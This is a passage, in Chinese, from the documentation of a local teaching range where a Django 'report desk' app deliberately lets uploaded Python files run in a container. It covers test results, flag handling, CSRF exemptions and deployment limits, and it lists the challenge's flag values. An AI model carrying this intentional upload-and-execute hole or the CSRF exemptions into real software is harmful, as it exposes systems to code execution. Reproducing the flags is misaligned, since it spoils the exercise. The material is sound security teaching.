| 自定义 FLAG 隔离 | ✅ 实例 B（项目 `cns-file-upload-flagtest`，端口 18013，`FLAG=flag{custom-file-upload-instance-b-7c4e9a12}`）26/26 通过；B 接受自定义值、拒绝开发默认值；A 拒绝 B 的值、接受开发默认值；测试后 B 已 `down` 清理 |
| 容器重启 | ✅ `docker compose restart` 后约 5 秒恢复 healthy；入口脚本在已有 0400 的 `/app/flag` 上重新写入成功，`/verify` 仍接受当前开发 Flag |
| 实例状态 | ✅ 主实例测试后重置为干净状态并在 `18003` 保持 healthy（镜像与文档一致，无测试残留文件） |

---

## 十、边界说明与注意事项

1. **仅限教学**：漏洞是刻意保留的，上传的 Python 代码会以应用用户身份在容器内执行，不能暴露到公网、校园网公共网段或生产环境。非 root 只是基本的进程隔离，并不能阻止同一 uid 的脚本读取 `/app/flag`。
2. **Flag 生命周期**：默认开发 Flag 为 `flag{dev_file_upload_python_django_2026}`（`flag.txt`）；生产/调度必须通过 `FLAG` 注入每实例唯一值，入口脚本每次启动覆盖写入 `/app/flag`。镜像内的 `/app/flag.txt` 只是开发回退，不对外提供且不打印到日志。`/verify` 在首次请求时读取 `/app/flag` 并缓存，容器重启会重新执行入口脚本，保持与当前注入值一致。
3. **数据不持久化到卷**：上传文件、运行记录和 SQLite 都在容器可写层 `/app/data`。`docker compose down` 会清空全部上传与报表记录，再次 `up` 得到空工作台；`docker compose restart` 保留数据。需要干净的重复演示时，直接 `down` 后 `up`。
4. **无登录认证**：这是本地单用户教学靶场，不提供账号体系；并发使用请由调度器为每个用户分配独立实例与独立 `FLAG`。真实业务应增加认证、授权与按用户隔离的上传/运行记录。
5. **CSRF 演示简化**：`/upload/`、`/files/<id>/run/`、`/verify` 为便于标准库脚本与平台调用而豁免 CSRF；页面表单仍带 token，CSRF 中间件保持启用。修复/生产化时应恢复校验，并在文档化的 API 场景中使用适当机制。
6. **资源与功能限制**：处理器超时 5 秒并在超时后终止整个进程组；stdout/stderr 各截断到 64KB；CSV 预览最多 5 行数据、8 列、64KB；上传本身未设置业务大小白名单（教学上保持「不限制」）。这些是运行与展示限制，不构成文件类型安全校验。单容器 512m 限制下实测峰值约 98.6MiB，无 OOM。
7. **上传归类规则**：只有后缀为 `.py` 的文件进入「报表处理器」并可运行；`.csv` 仅预览；其余文件在「其他文件」列出，不提供预览或运行操作。攻击只需上传 `.py`，因此该规则不改变漏洞可利用性。
8. **镜像构建网络**：首次构建需要能拉取 `python:3.12-slim` 与 PyPI 锁定依赖；本机已验证成功。Dockerfile 未使用 `# syntax=` 指令，避免 Docker Hub 前端镜像拉取的额外网络依赖。
9. **截图**：界面截图见 [`docs/evidence/01-reportdesk-workspace.png`](docs/evidence/01-reportdesk-workspace.png)；自动化证据与复现命令见第七、九节。
10. **目录契约**：场景目录 `challenges/file-upload-python-django/` 与 `meta.json.id`、`meta.appService`、`meta.appPort` 一致；调度器可按 `meta.json` 使用 `compose`、端口与 `/verify`。
